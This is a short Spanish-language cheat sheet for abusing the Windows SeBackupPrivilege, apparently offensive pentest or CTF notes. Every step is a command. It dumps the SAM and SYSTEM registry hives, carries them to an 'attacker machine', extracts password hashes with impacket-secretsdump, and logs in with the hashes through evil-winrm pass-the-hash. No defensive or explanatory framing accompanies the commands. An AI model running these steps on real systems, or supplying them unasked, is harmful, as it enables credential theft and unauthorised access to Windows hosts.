# Aprovechando el permiso SeBackupPrivilege 

### Ver privilegios de mi usuario:
`whoami /priv`
Dispone del privilegio SeBackupPrivilege

### Volcamos registro SAM y SYSTEM en un archivo de respaldo:
`reg save hklm\sam <ruta destino>\sam.hive`

`reg save hklm\system <ruta destino>\system.hive`

### Descargar archivos a máquina atacante y extraemos:
`impacket-secretsdump -sam sam.hive -system system.hive LOCAL`

### Pass-The-Hash:
`evil-winrm -i <IP> -u <usuario> -H <hash>`